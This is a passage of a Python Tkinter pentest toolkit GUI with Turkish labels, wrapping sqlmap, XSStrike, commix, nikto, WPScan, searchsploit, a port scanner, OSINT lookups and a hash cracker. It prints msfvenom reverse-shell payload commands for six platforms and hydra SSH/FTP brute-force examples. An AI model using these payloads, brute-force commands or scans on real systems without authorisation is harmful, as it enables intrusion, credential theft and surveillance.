                self.msf_result.insert(tk.END, "Otomatik exploit için önce hedef bilgileri toplanmalıdır.\n")
                self.msf_result.insert(tk.END, "Önerilen: Nmap ile port taraması yapın.\n")
        
        threading.Thread(target=run, daemon=True).start()
        self.log(f"Auto exploit başlatıldı: {target} - {exploit}", "INFO")
    
    def generate_msf_payload(self):
        self.msf_result.insert(tk.END, "\n=== Metasploit Payload'ları ===\n")
        payloads = [
            "Windows: msfvenom -p windows/meterpreter/reverse_tcp LHOST= LPORT= -f exe -o shell.exe",
            "Linux: msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST= LPORT= -f elf -o shell.elf",
            "PHP: msfvenom -p php/meterpreter_reverse_tcp LHOST= LPORT= -f raw -o shell.php",
            "Python: msfvenom -p python/meterpreter/reverse_tcp LHOST= LPORT= -o shell.py",
            "Android: msfvenom -p android/meterpreter/reverse_tcp LHOST= LPORT= -o shell.apk",
            "Mac: msfvenom -p osx/x64/meterpreter/reverse_tcp LHOST= LPORT= -f macho -o shell.macho"
        ]
        for p in payloads:
            self.msf_result.insert(tk.END, p + "\n")
    
    def search_exploit_db(self):
        query = self.exploit_search.get().strip()
        if not query:
            self.exploit_result.delete(1.0, tk.END)
            self.exploit_result.insert(tk.END, "Lütfen bir CVE ID veya açıklama girin!")
            return
        
        self.exploit_result.delete(1.0, tk.END)
        self.exploit_result.insert(tk.END, f"Exploit aranıyor: {query}\n\n")
        
        def run():
            try:
                proc = subprocess.run(["searchsploit", query], capture_output=True, text=True, timeout=30)
                if proc.stdout:
                    self.exploit_result.insert(tk.END, proc.stdout)
                else:
                    self.exploit_result.insert(tk.END, "Exploit bulunamadı.\n")
            except FileNotFoundError:
                self.exploit_result.insert(tk.END, "Searchsploit bulunamadı! Exploit-DB kurulu değil.\n")
                self.exploit_result.insert(tk.END, "\nManuel Exploit-DB araması: https://www.exploit-db.com/\n")
            except Exception as e:
                self.exploit_result.insert(tk.END, f"Hata: {e}\n")
        
        threading.Thread(target=run, daemon=True).start()
    
    def run_sqlmap(self):
        target = self.nuclei_target.get().strip() or self.msf_target.get().strip()
        if not target:
            self.webexploit_result.delete(1.0, tk.END)
            self.webexploit_result.insert(tk.END, "Lütfen bir hedef URL girin!\n")
            return
        
        self.webexploit_result.delete(1.0, tk.END)
        self.webexploit_result.insert(tk.END, f"SQLmap taraması başlatılıyor: {target}\n\n")
        
        def run():
            try:
                cmd = ["sqlmap", "-u", target, "--batch", "--level=1"]
                proc = subprocess.run(cmd, capture_output=True, text=True, timeout=120)
                self.webexploit_result.insert(tk.END, proc.stdout if proc.stdout else "Sonuç bulunamadı.\n")
            except FileNotFoundError:
                self.webexploit_result.insert(tk.END, "SQLmap bulunamadı! Kurulum: pip install sqlmap\n")
            except Exception as e:
                self.webexploit_result.insert(tk.END, f"Hata: {e}\n")
        
        threading.Thread(target=run, daemon=True).start()
    
    def run_xsstrike(self):
        target = self.nuclei_target.get().strip()
        if not target:
            self.webexploit_result.delete(1.0, tk.END)
            self.webexploit_result.insert(tk.END, "Lütfen bir hedef URL girin!\n")
            return
        
        self.webexploit_result.delete(1.0, tk.END)
        self.webexploit_result.insert(tk.END, f"XSStrike taraması başlatılıyor: {target}\n\n")
        
        def run():
            try:
                cmd = ["xsstrike", "-u", target]
                proc = subprocess.run(cmd, capture_output=True, text=True, timeout=60)
                self.webexploit_result.insert(tk.END, proc.stdout if proc.stdout else "Sonuç bulunamadı.\n")
            except FileNotFoundError:
                self.webexploit_result.insert(tk.END, "XSStrike bulunamadı! Kurulum: pip install xsstrike\n")
            except Exception as e:
                self.webexploit_result.insert(tk.END, f"Hata: {e}\n")
        
        threading.Thread(target=run, daemon=True).start()
    
    def run_commix(self):
        target = self.nuclei_target.get().strip()
        if not target:
            self.webexploit_result.delete(1.0, tk.END)
            self.webexploit_result.insert(tk.END, "Lütfen bir hedef URL girin!\n")
            return
        
        self.webexploit_result.delete(1.0, tk.END)
        self.webexploit_result.insert(tk.END, f"Commix taraması başlatılıyor: {target}\n\n")
        
        def run():
            try:
                cmd = ["commix", "-u", target, "--batch"]
                proc = subprocess.run(cmd, capture_output=True, text=True, timeout=90)
                self.webexploit_result.insert(tk.END, proc.stdout if proc.stdout else "Sonuç bulunamadı.\n")
            except FileNotFoundError:
                self.webexploit_result.insert(tk.END, "Commix bulunamadı! Kurulum: git clone https://github.com/commixproject/commix.git\n")
            except Exception as e:
                self.webexploit_result.insert(tk.END, f"Hata: {e}\n")
        
        threading.Thread(target=run, daemon=True).start()
    
    def run_hydra(self):
        self.webexploit_result.delete(1.0, tk.END)
        self.webexploit_result.insert(tk.END, "Hydra Bruteforce - Kullanım:\n")
        self.webexploit_result.insert(tk.END, "  hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://192.168.1.1\n")
        self.webexploit_result.insert(tk.END, "  hydra -L users.txt -P pass.txt ftp://192.168.1.1\n\n")
        self.webexploit_result.insert(tk.END, "Kurulum: sudo apt install hydra (Linux)\n")
    
    def run_john(self):
        self.webexploit_result.delete(1.0, tk.END)
        self.webexploit_result.insert(tk.END, "John the Ripper - Kullanım:\n")
        self.webexploit_result.insert(tk.END, "  john --format=md5 hash.txt\n")
        self.webexploit_result.insert(tk.END, "  john --wordlist=wordlist.txt --format=sha256 hash.txt\n\n")
        self.webexploit_result.insert(tk.END, "Kurulum: https://www.openwall.com/john/\n")
    
    def run_searchsploit(self):
        query = self.exploit_search.get().strip() or "exploit"
        self.webexploit_result.delete(1.0, tk.END)
        self.webexploit_result.insert(tk.END, f"Searchsploit - {query}\n\n")
        
        def run():
            try:
                proc = subprocess.run(["searchsploit", query], capture_output=True, text=True, timeout=30)
                self.webexploit_result.insert(tk.END, proc.stdout if proc.stdout else "Sonuç bulunamadı.\n")
            except FileNotFoundError:
                self.webexploit_result.insert(tk.END, "Searchsploit bulunamadı!\n")
            except Exception as e:
                self.webexploit_result.insert(tk.END, f"Hata: {e}\n")
        
        threading.Thread(target=run, daemon=True).start()
    
    def run_nikto(self):
        target = self.nuclei_target.get().strip()
        if not target:
            self.webexploit_result.delete(1.0, tk.END)
            self.webexploit_result.insert(tk.END, "Lütfen bir hedef URL girin!\n")
            return
        
        self.webexploit_result.delete(1.0, tk.END)
        self.webexploit_result.insert(tk.END, f"Nikto taraması başlatılıyor: {target}\n\n")
        
        def run():
            try:
                cmd = ["nikto", "-h", target]
                proc = subprocess.run(cmd, capture_output=True, text=True, timeout=120)
                self.webexploit_result.insert(tk.END, proc.stdout if proc.stdout else "Sonuç bulunamadı.\n")
            except FileNotFoundError:
                self.webexploit_result.insert(tk.END, "Nikto bulunamadı!\n")
            except Exception as e:
                self.webexploit_result.insert(tk.END, f"Hata: {e}\n")
        
        threading.Thread(target=run, daemon=True).start()
    
    def run_wpscan(self):
        target = self.nuclei_target.get().strip()
        if not target:
            self.webexploit_result.delete(1.0, tk.END)
            self.webexploit_result.insert(tk.END, "Lütfen bir hedef URL girin!\n")
            return
        
        self.webexploit_result.delete(1.0, tk.END)
        self.webexploit_result.insert(tk.END, f"WPScan taraması başlatılıyor: {target}\n\n")
        
        def run():
            try:
                cmd = ["wpscan", "--url", target, "--no-update"]
                proc = subprocess.run(cmd, capture_output=True, text=True, timeout=120)
                self.webexploit_result.insert(tk.END, proc.stdout if proc.stdout else "Sonuç bulunamadı.\n")
            except FileNotFoundError:
                self.webexploit_result.insert(tk.END, "WPScan bulunamadı! Kurulum: gem install wpscan\n")
            except Exception as e:
                self.webexploit_result.insert(tk.END, f"Hata: {e}\n")
        
        threading.Thread(target=run, daemon=True).start()
    
    # ========== NETWORK SEKMESİ ==========
    
    def create_network_tab(self, parent):
        tab = tk.Frame(parent, bg='#2a2a2a')
        parent.add(tab, text="🔌 Network")
        
        main_frame = tk.Frame(tab, bg='#2a2a2a')
        main_frame.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)
        
        tk.Label(main_frame, text="Hedef:", fg='white', bg='#2a2a2a', font=('Arial', 10, 'bold')).pack(anchor='w', pady=5)
        self.network_target = tk.Entry(main_frame, bg='black', fg='white', width=60, font=('Consolas', 10))
        self.network_target.pack(fill=tk.X, pady=5)
        
        btn_frame = tk.Frame(main_frame, bg='#2a2a2a')
        btn_frame.pack(fill=tk.X, pady=10)
        
        tk.Button(btn_frame, text="🔍 SUBDOMAIN BUL", command=lambda: self.run_simple_subdomain(), 
                 bg='#cc0000', fg='white', width=15).pack(side=tk.LEFT, padx=5)
        tk.Button(btn_frame, text="🔍 DNS SORGU", command=lambda: self.run_simple_dns(), 
                 bg='#cc0000', fg='white', width=15).pack(side=tk.LEFT, padx=5)
        tk.Button(btn_frame, text="🔍 WHOIS SORGU", command=lambda: self.run_simple_whois(), 
                 bg='#cc0000', fg='white', width=15).pack(side=tk.LEFT, padx=5)
        tk.Button(btn_frame, text="🔍 PORT TARA", command=lambda: self.run_simple_port_scan(), 
                 bg='#cc0000', fg='white', width=15).pack(side=tk.LEFT, padx=5)
        
        self.network_result = scrolledtext.ScrolledText(main_frame, bg='black', fg='#00ff00', height=20, font=('Consolas', 9))
        self.network_result.pack(fill=tk.BOTH, expand=True, pady=5)
    
    def run_simple_subdomain(self):
        target = self.network_target.get().strip()
        if not target:
            self.network_result.delete(1.0, tk.END)
            self.network_result.insert(tk.END, "Lütfen bir hedef domain girin!")
            return
        
        self.network_result.delete(1.0, tk.END)
        self.network_result.insert(tk.END, f"Subdomain bulma: {target}\n\n")
        
        sub_list = ["www", "mail", "ftp", "admin", "dev", "test", "api", "blog", "shop"]
        for sub in sub_list:
            subdomain = f"{sub}.{target}"
            try:
                ip = socket.gethostbyname(subdomain)
                self.network_result.insert(tk.END, f"[+] {subdomain} -> {ip}\n")
            except:
                pass
    
    def run_simple_dns(self):
        target = self.network_target.get().strip()
        if not target:
            self.network_result.delete(1.0, tk.END)
            self.network_result.insert(tk.END, "Lütfen bir hedef domain/IP girin!")
            return
        
        self.network_result.delete(1.0, tk.END)
        try:
            ip = socket.gethostbyname(target)
            self.network_result.insert(tk.END, f"DNS: {target} -> {ip}\n")
        except:
            self.network_result.insert(tk.END, f"DNS sorgusu başarısız!\n")
    
    def run_simple_whois(self):
        target = self.network_target.get().strip()
        if not target:
            self.network_result.delete(1.0, tk.END)
            self.network_result.insert(tk.END, "Lütfen bir hedef domain/IP girin!")
            return
        
        self.network_result.delete(1.0, tk.END)
        if whois_available:
            try:
                w = whois.whois(target)
                self.network_result.insert(tk.END, f"Domain: {w.domain_name}\n")
                self.network_result.insert(tk.END, f"Kayıt: {w.registrar}\n")
                self.network_result.insert(tk.END, f"Oluşturma: {w.creation_date}\n")
                self.network_result.insert(tk.END, f"Bitiş: {w.expiration_date}\n")
            except:
                self.network_result.insert(tk.END, "Whois bilgisi alınamadı.\n")
        else:
            self.network_result.insert(tk.END, "python-whois kurulu değil!\n")
    
    def run_simple_port_scan(self):
        target = self.network_target.get().strip()
        if not target:
            self.network_result.delete(1.0, tk.END)
            self.network_result.insert(tk.END, "Lütfen bir hedef IP/domain girin!")
            return
        
        self.network_result.delete(1.0, tk.END)
        ports = [21,22,23,25,80,443,445,3306,3389,8080]
        self.network_result.insert(tk.END, f"Port taraması: {target}\n\n")
        
        for port in ports:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(1)
                result = sock.connect_ex((target, port))
                if result == 0:
                    services = {21:"FTP",22:"SSH",23:"Telnet",25:"SMTP",80:"HTTP",443:"HTTPS",445:"SMB",3306:"MySQL",3389:"RDP",8080:"HTTP-Alt"}
                    self.network_result.insert(tk.END, f"[+] Port {port} AÇIK - {services.get(port, 'Unknown')}\n")
                sock.close()
            except:
                pass
    
    def create_osint_tab(self, parent):
        tab = tk.Frame(parent, bg='#2a2a2a')
        parent.add(tab, text="🕵 OSINT")
        
        main_frame = tk.Frame(tab, bg='#2a2a2a')
        main_frame.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)
        
        tk.Label(main_frame, text="OSINT Aracı Seçin:", fg='white', bg='#2a2a2a', font=('Arial', 12, 'bold')).pack(anchor='w', pady=5)
        self.osint_tool = ttk.Combobox(main_frame, values=[
            "Email OSINT", "Domain OSINT", "IP OSINT", "Username OSINT", 
            "Phone OSINT", "GitHub OSINT", "HaveIBeenPwned", "Google Dork"
        ], width=30)
        self.osint_tool.pack(anchor='w', pady=5)
        self.osint_tool.set("Email OSINT")
        
        tk.Label(main_frame, text="Hedef (email/domain/ip/username):", fg='white', bg='#2a2a2a', font=('Arial', 10, 'bold')).pack(anchor='w', pady=5)
        self.osint_target = tk.Entry(main_frame, bg='black', fg='white', width=60, font=('Consolas', 10))
        self.osint_target.pack(fill=tk.X, pady=5)
        
        btn_frame = tk.Frame(main_frame, bg='#2a2a2a')
        btn_frame.pack(fill=tk.X, pady=10)
        tk.Button(btn_frame, text="🔍 OSINT ARAŞTIRMASI YAP", command=self.run_osint, 
                 bg='#cc0000', fg='white', font=('Arial', 11, 'bold'), width=25).pack(side=tk.LEFT, padx=5)
        tk.Button(btn_frame, text="🌐 SOSYAL MEDYA ARA", command=self.run_social_media_osint, 
                 bg='#0066aa', fg='white', font=('Arial', 11, 'bold'), width=20).pack(side=tk.LEFT, padx=5)
        
        tk.Label(main_frame, text="OSINT Sonuçları:", fg='white', bg='#2a2a2a', font=('Arial', 10, 'bold')).pack(anchor='w', pady=5)
        self.osint_result = scrolledtext.ScrolledText(main_frame, bg='black', fg='#00ff00', height=15, font=('Consolas', 9))
        self.osint_result.pack(fill=tk.BOTH, expand=True, pady=5)
        tk.Button(main_frame, text="📋 SONUÇLARI KOPYALA", command=self.copy_osint_result, bg='green', fg='white', width=20).pack(pady=5)
    
    def run_osint(self):
        target = self.osint_target.get().strip()
        tool = self.osint_tool.get()
        if not target:
            self.osint_result.delete(1.0, tk.END)
            self.osint_result.insert(tk.END, "Lütfen bir hedef girin!")
            return
        
        self.osint_result.delete(1.0, tk.END)
        self.osint_result.insert(tk.END, f"OSINT Araştırması başlatıldı...\nAraç: {tool}\nHedef: {target}\n\n")
        
        def run():
            results = []
            if tool == "Email OSINT":
                results = self.osint.search_email(target)
            elif tool == "Domain OSINT":
                results = self.osint.search_domain(target)
            elif tool == "IP OSINT":
                results = self.osint.search_shodan(target)
            elif tool == "Username OSINT":
                results = self.osint.search_social_media(target)
            elif tool == "Phone OSINT":
                results = self.osint.search_phone(target)
            elif tool == "GitHub OSINT":
                results = self.osint.search_github(target)
            elif tool == "HaveIBeenPwned":
                results = self.osint.search_haveibeenpwned(target)
            elif tool == "Google Dork":
                results = self.osint.search_google(target)
            
            for result in results:
                self.osint_result.insert(tk.END, result + "\n")
        
        threading.Thread(target=run, daemon=True).start()
        self.log(f"OSINT araştırması başlatıldı: {tool} - {target}", "INFO")
    
    def run_social_media_osint(self):
        username = self.osint_target.get().strip()
        if not username:
            self.osint_result.delete(1.0, tk.END)
            self.osint_result.insert(tk.END, "Lütfen bir kullanıcı adı girin!")
            return
        self.osint_result.delete(1.0, tk.END)
        self.osint_result.insert(tk.END, f"Sosyal Medya Araştırması: {username}\n\n")
        results = self.osint.search_social_media(username)
        for result in results:
            self.osint_result.insert(tk.END, result + "\n")
        self.log(f"Sosyal medya araştırması: {username}", "INFO")
    
    def copy_osint_result(self):
        result = self.osint_result.get(1.0, tk.END).strip()
        if result:
            self.root.clipboard_clear()
            self.root.clipboard_append(result)
            self.log("OSINT sonuçları panoya kopyalandı", "SUCCESS")
    
    def create_crypto_tab(self, parent):
        tab = tk.Frame(parent, bg='#2a2a2a')
        parent.add(tab, text="🔐 CRYPTO")
        
        crypto_notebook = ttk.Notebook(tab)
        crypto_notebook.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)
        
        # ENCODE/DECODE
        encode_frame = tk.Frame(crypto_notebook, bg='#2a2a2a')
        crypto_notebook.add(encode_frame, text="📝 Encode/Decode")
        
        ed_frame = tk.Frame(encode_frame, bg='#2a2a2a')
        ed_frame.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)
        
        tk.Label(ed_frame, text="Format:", fg='white', bg='#2a2a2a').grid(row=0, column=0, sticky='w', pady=5)
        self.encode_format = ttk.Combobox(ed_frame, values=["Base64", "Hex", "URL", "ROT13"], width=15)
        self.encode_format.grid(row=0, column=1, pady=5)
        self.encode_format.set("Base64")
        
        tk.Label(ed_frame, text="İşlem:", fg='white', bg='#2a2a2a').grid(row=0, column=2, sticky='w', pady=5, padx=10)
        self.encode_action = ttk.Combobox(ed_frame, values=["Encode", "Decode"], width=15)
        self.encode_action.grid(row=0, column=3, pady=5)
        self.encode_action.set("Encode")
        
        tk.Label(ed_frame, text="Giriş Metni:", fg='white', bg='#2a2a2a', font=('Arial', 10, 'bold')).grid(row=1, column=0, columnspan=4, sticky='w', pady=5)
        self.encode_input = scrolledtext.ScrolledText(ed_frame, bg='black', fg='white', height=6, font=('Consolas', 10))
        self.encode_input.grid(row=2, column=0, columnspan=4, sticky='ew', pady=5)
        
        tk.Button(ed_frame, text="▶ DÖNÜŞTÜR", command=self.process_encode_decode, bg='#0066aa', fg='white', 
                 font=('Arial', 10, 'bold'), width=20).grid(row=3, column=0, columnspan=4, pady=10)
        
        tk.Label(ed_frame, text="Sonuç:", fg='white', bg='#2a2a2a', font=('Arial', 10, 'bold')).grid(row=4, column=0, columnspan=4, sticky='w', pady=5)
        self.encode_output = scrolledtext.ScrolledText(ed_frame, bg='black', fg='#00ff00', height=6, font=('Consolas', 10))
        self.encode_output.grid(row=5, column=0, columnspan=4, sticky='ew', pady=5)
        
        tk.Button(ed_frame, text="📋 KOPYALA", command=self.copy_encode_output, bg='green', fg='white', width=15).grid(row=6, column=0, pady=5)
        
        # HASH CRACKER
        hash_frame = tk.Frame(crypto_notebook, bg='#2a2a2a')
        crypto_notebook.add(hash_frame, text="💣 Hash Cracker")
        
        hc_frame = tk.Frame(hash_frame, bg='#2a2a2a')
        hc_frame.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)
        
        tk.Label(hc_frame, text="Hash Tipi:", fg='white', bg='#2a2a2a').grid(row=0, column=0, sticky='w', pady=5)
        self.hash_type = ttk.Combobox(hc_frame, values=["md5", "sha1", "sha256", "sha512", "auto"], width=15)
        self.hash_type.grid(row=0, column=1, pady=5)
        self.hash_type.set("auto")
        
        tk.Label(hc_frame, text="Hash Değeri:", fg='white', bg='#2a2a2a', font=('Arial', 10, 'bold')).grid(row=1, column=0, columnspan=2, sticky='w', pady=5)
        self.hash_input = tk.Entry(hc_frame, bg='black', fg='white', width=60, font=('Consolas', 10))
        self.hash_input.grid(row=2, column=0, columnspan=2, sticky='ew', pady=5)
        
        tk.Button(hc_frame, text="🔓 HASH KIR", command=self.crack_hash, bg='#cc0000', fg='white', 
                 font=('Arial', 11, 'bold'), width=25).grid(row=3, column=0, columnspan=2, pady=10)
        
        tk.Label(hc_frame, text="Sonuç:", fg='white', bg='#2a2a2a', font=('Arial', 10, 'bold')).grid(row=4, column=0, columnspan=2, sticky='w', pady=5)
        self.hash_result = scrolledtext.ScrolledText(hc_frame, bg='black', fg='#00ff00', height=6, font=('Consolas', 10))
        self.hash_result.grid(row=5, column=0, columnspan=2, sticky='ew', pady=5)
        
        # HASH GENERATOR
        hg_frame = tk.Frame(crypto_notebook, bg='#2a2a2a')
        crypto_notebook.add(hg_frame, text="🔑 Hash Generator")
        
        hg_main_frame = tk.Frame(hg_frame, bg='#2a2a2a')
        hg_main_frame.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)
        
        tk.Label(hg_main_frame, text="Metin:", fg='white', bg='#2a2a2a', font=('Arial', 10, 'bold')).pack(anchor='w', pady=5)
        self.hash_gen_input = tk.Entry(hg_main_frame, bg='black', fg='white', width=70, font=('Consolas', 10))
        self.hash_gen_input.pack(fill=tk.X, pady=5)
        self.hash_gen_input.insert(0, "password123")
        
        tk.Button(hg_main_frame, text="🔨 HASH OLUŞTUR", command=self.generate_hashes, bg='#0066aa', fg='white', 
                 font=('Arial', 11, 'bold'), width=25).pack(pady=10)
        
        self.hash_gen_result = scrolledtext.ScrolledText(hg_main_frame, bg='black', fg='#00ff00', height=10, font=('Consolas', 10))
        self.hash_gen_result.pack(fill=tk.BOTH, expand=True, pady=5)
        tk.Button(hg_main_frame, text="📋 KOPYALA", command=self.copy_hash_result, bg='green', fg='white', width=15).pack(pady=5)
    
    def process_encode_decode(self):
        input_text = self.encode_input.get(1.0, tk.END).strip()
        if not input_text:
            self.encode_output.delete(1.0, tk.END)
            self.encode_output.insert(tk.END, "Lütfen giriş metni girin!")
            return
        
        format_type = self.encode_format.get().lower()
        action = self.encode_action.get().lower()
        
        result = ""
        if format_type == "base64":
            if action == "encode":
                result = self.encoder_decoder.encode_base64(input_text)
            else:
                result = self.encoder_decoder.decode_base64(input_text)
        elif format_type == "hex":
            if action == "encode":
                result = self.encoder_decoder.encode_hex(input_text)
            else:
                result = self.encoder_decoder.decode_hex(input_text)
        elif format_type == "url":
            if action == "encode":
                result = self.encoder_decoder.encode_url(input_text)
            else:
                result = self.encoder_decoder.decode_url(input_text)
        elif format_type == "rot13":
            result = self.encoder_decoder.encode_rot13(input_text)
        
        self.encode_output.delete(1.0, tk.END)
        self.encode_output.insert(tk.END, result)
        self.log(f"{format_type.upper()} {action} işlemi tamamlandı", "SUCCESS")
    
    def copy_encode_output(self):
        result = self.encode_output.get(1.0, tk.END).strip()
        if result:
            self.root.clipboard_clear()
            self.root.clipboard_append(result)
            self.log("Sonuç panoya kopyalandı", "SUCCESS")
    
    def crack_hash(self):
        target_hash = self.hash_input.get().strip()
        if not target_hash:
            self.hash_result.delete(1.0, tk.END)
            self.hash_result.insert(tk.END, "Lütfen bir hash değeri girin!")
            return
        
        self.hash_result.delete(1.0, tk.END)
        self.hash_result.insert(tk.END, f"Hash kırma işlemi başlatıldı...\nHash: {target_hash}\n\n")
        
        hash_type = self.hash_type.get().lower()
        if hash_type == "auto":
            hash_type = self.hash_cracker.identify_hash(target_hash)
            self.hash_result.insert(tk.END, f"Tahmin edilen hash tipi: {hash_type}\n")
        
        self.hash_cracker.set_wordlist(self.wordlist)
        
        def crack_thread():
            result = self.hash_cracker.crack_hash(target_hash, hash_type)
            if result:
                self.hash_result.insert(tk.END, f"\n✅ HASH KIRILDI!\nŞifre: {result}\n")
                self.log(f"Hash kırıldı: {target_hash} -> {result}", "SUCCESS")
            else:
                self.hash_result.insert(tk.END, f"\n❌ Hash kırılamadı!\nDaha büyük bir wordlist deneyin.\n")
                self.log(f"Hash kırılamadı: {target_hash}", "WARNING")
        
        threading.Thread(target=crack_thread, daemon=True).start()
    
    def generate_hashes(self):
        text = self.hash_gen_input.get().strip()
        if not text:
            self.hash_gen_result.delete(1.0, tk.END)
            self.hash_gen_result.insert(tk.END, "Lütfen bir metin girin!")
            return
        
        result = f"Metin: {text}\n\n"
        result += f"MD5:     {hashlib.md5(text.encode()).hexdigest()}\n"
        result += f"SHA1:    {hashlib.sha1(text.encode()).hexdigest()}\n"
        result += f"SHA256:  {hashlib.sha256(text.encode()).hexdigest()}\n"
        result += f"SHA512:  {hashlib.sha512(text.encode()).hexdigest()}\n"
        result += f"Base64:  {base64.b64encode(text.encode()).decode()}\n"
        result += f"Hex:     {text.encode().hex()}\n"
        
        self.hash_gen_result.delete(1.0, tk.END)
        self.hash_gen_result.insert(tk.END, result)
        self.log(f"Hash'ler oluşturuldu: {text}", "SUCCESS")
    
    def copy_hash_result(self):
        result = self.hash_gen_result.get(1.0, tk.END).strip()
        if result:
            self.root.clipboard_clear()
            self.root.clipboard_append(result)
            self.log("Hash sonuçları panoya kopyalandı", "SUCCESS")
    
    def create_wordlist_tab(self, parent):
        tab = tk.Frame(parent, bg='#2a2a2a')
        parent.add(tab, text="📖 Wordlist")
        
        wl_frame = tk.Frame(tab, bg='#2a2a2a')
        wl_frame.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)
        
        self.wordlist_listbox = tk.Listbox(wl_frame, bg='black', fg='#00ff00', height=12, font=('Consolas', 9))
        self.wordlist_listbox.pack(fill=tk.BOTH, expand=True, pady=10)
        self.refresh_wordlist_display()
        
        btn_frame = tk.Frame(wl_frame, bg='#2a2a2a')
        btn_frame.pack(fill=tk.X, pady=5)
        tk.Button(btn_frame, text="➕ KELİME EKLE", command=self.add_wordlist_word, bg='green', fg='white', width=12).pack(side=tk.LEFT, padx=5)
        tk.Button(btn_frame, text="❌ KELİME SİL", command=self.delete_wordlist_word, bg='red', fg='white', width=12).pack(side=tk.LEFT, padx=5)
        tk.Button(btn_frame, text="📁 DOSYADAN YÜKLE", command=self.load_wordlist_file, bg='blue', fg='white', width=15).pack(side=tk.LEFT, padx=5)
        tk.Button(btn_frame, text="💾 KAYDET", command=self.save_wordlist, bg='purple', fg='white', width=12).pack(side=tk.LEFT, padx=5)
    
    def refresh_wordlist_display(self):
        self.wordlist_listbox.delete(0, tk.END)
        for word in self.wordlist:
            self.wordlist_listbox.insert(tk.END, word)
    
    def add_wordlist_word(self):
        word = simpledialog.askstring("Kelime Ekle", "Eklenecek kelime:")
        if word:
            self.wordlist.append(word)
            self.wordlist_listbox.insert(tk.END, word)
            self.log(f"Kelime eklendi: {word}", "SUCCESS")
    
    def delete_wordlist_word(self):
        selected = self.wordlist_listbox.curselection()
        if selected:
            word = self.wordlist_listbox.get(selected[0])
            self.wordlist.remove(word)
            self.wordlist_listbox.delete(selected[0])
            self.log(f"Kelime silindi: {word}", "INFO")
    
    def load_wordlist_file(self):
        path = filedialog.askopenfilename(filetypes=[("Text files","*.txt"), ("Wordlist","*.lst")])
        if path:
            with open(path, 'r', encoding='utf-8', errors='ignore') as f:
                words = [l.strip() for l in f if l.strip()]
                self.wordlist.extend(words)
                self.refresh_wordlist_display()
                self.hash_cracker.set_wordlist(self.wordlist)
                self.log(f"{len(words)} kelime yüklendi", "SUCCESS")
    
    def save_wordlist(self):
        path = filedialog.asksaveasfilename(defaultextension=".txt", filetypes=[("Text files","*.txt")])
        if path:
            with open(path, 'w', encoding='utf-8') as f:
                for word in self.wordlist:
                    f.write(word + "\n")
            self.log(f"Wordlist kaydedildi: {path}", "SUCCESS")
    
    def create_settings_tab(self, parent):
        tab = tk.Frame(parent, bg='#2a2a2a')
        parent.add(tab, text="⚙ Ayarlar")
        settings_frame = tk.Frame(tab, bg='#2a2a2a')
        settings_frame.pack(padx=20, pady=20)
        
        tk.Label(settings_frame, text="Thread Sayısı:", fg='white', bg='#2a2a2a').grid(row=0, column=0, sticky='w', pady=5)
        self.thread_entry = tk.Entry(settings_frame, bg='black', fg='white', width=15)
        self.thread_entry.insert(0, str(self.settings["thread_count"]))
        self.thread_entry.grid(row=0, column=1, pady=5)
        
        tk.Label(settings_frame, text="Timeout (sn):", fg='white', bg='#2a2a2a').grid(row=1, column=0, sticky='w', pady=5)
        self.timeout_entry = tk.Entry(settings_frame, bg='black', fg='white', width=15)
        self.timeout_entry.insert(0, str(self.settings["timeout"]))
        self.timeout_entry.grid(row=1, column=1, pady=5)
        
        self.deep_var = tk.BooleanVar(value=self.settings["deep_scan"])
        tk.Checkbutton(settings_frame, text="Derin Tarama", variable=self.deep_var,
                      bg='#2a2a2a', fg='white').grid(row=2, column=0, columnspan=2, sticky='w', pady=5)
        
        tk.Button(settings_frame, text="AYARLARI KAYDET", command=self.save_settings,
                 bg='#0066aa', fg='white', font=('Arial', 10, 'bold'), width=20).grid(row=3, column=0, columnspan=2, pady=20)
    
    def save_settings(self):
        try:
            self.settings["thread_count"] = int(self.thread_entry.get())
            self.settings["timeout"] = int(self.timeout_entry.get())
            self.settings["deep_scan"] = self.deep_var.get()
            self.log("Ayarlar kaydedildi", "SUCCESS")
        except Exception as e:
            self.log(f"Ayarlar kaydedilirken hata: {e}", "ERROR")
    
    def create_targets_tab(self, parent):
        tab = tk.Frame(parent, bg='#2a2a2a')
        parent.add(tab, text="📁 Hedefler")
        
        add_frame = tk.Frame(tab, bg='#2a2a2a')
        add_frame.pack(fill=tk.X, padx=10, pady=10)
        tk.Label(add_frame, text="Hedef:", fg='white', bg='#2a2a2a', font=('Arial', 10)).pack(side=tk.LEFT, padx=5)
        self.single_target = tk.Entry(add_frame, bg='black', fg='white', width=40, font=('Arial', 10))
        self.single_target.pack(side=tk.LEFT, padx=5)
        tk.Button(add_frame, text="EKLE", command=self.add_single_target, bg='green', fg='white', width=8).pack(side=tk.LEFT, padx=5)
        tk.Button(add_frame, text="PİNG", command=self.ping_target, bg='blue', fg='white', width=8).pack(side=tk.LEFT, padx=5)
        
        load_frame = tk.Frame(tab, bg='#2a2a2a')
        load_frame.pack(fill=tk.X, padx=10, pady=5)
        tk.Button(load_frame, text="DOSYADAN YÜKLE", command=self.load_targets, 
                 bg='gray', fg='white', width=15).pack(side=tk.LEFT, padx=5)
        
        self.target_listbox = tk.Listbox(tab, bg='black', fg='#00ff00', height=12, selectmode=tk.EXTENDED, font=('Consolas', 9))
        self.target_listbox.pack(fill=tk.BOTH, expand=True, padx=10, pady=5)
        
        btn_frame = tk.Frame(tab, bg='#2a2a2a')
        btn_frame.pack(fill=tk.X, padx=10, pady=5)
        tk.Button(btn_frame, text="SEÇİLİ SİL", command=self.remove_selected, bg='red', fg='white', width=12).pack(side=tk.LEFT, padx=5)
        tk.Button(btn_frame, text="TÜMÜNÜ TEMİZLE", command=self.clear_targets, bg='orange', fg='white', width=15).pack(side=tk.LEFT, padx=5)
    
    def create_report_tab(self, parent):
        tab = tk.Frame(parent, bg='#2a2a2a')
        parent.add(tab, text="📊 Rapor")
        
        btn_frame = tk.Frame(tab, bg='#2a2a2a')
        btn_frame.pack(fill=tk.X, padx=10, pady=5)
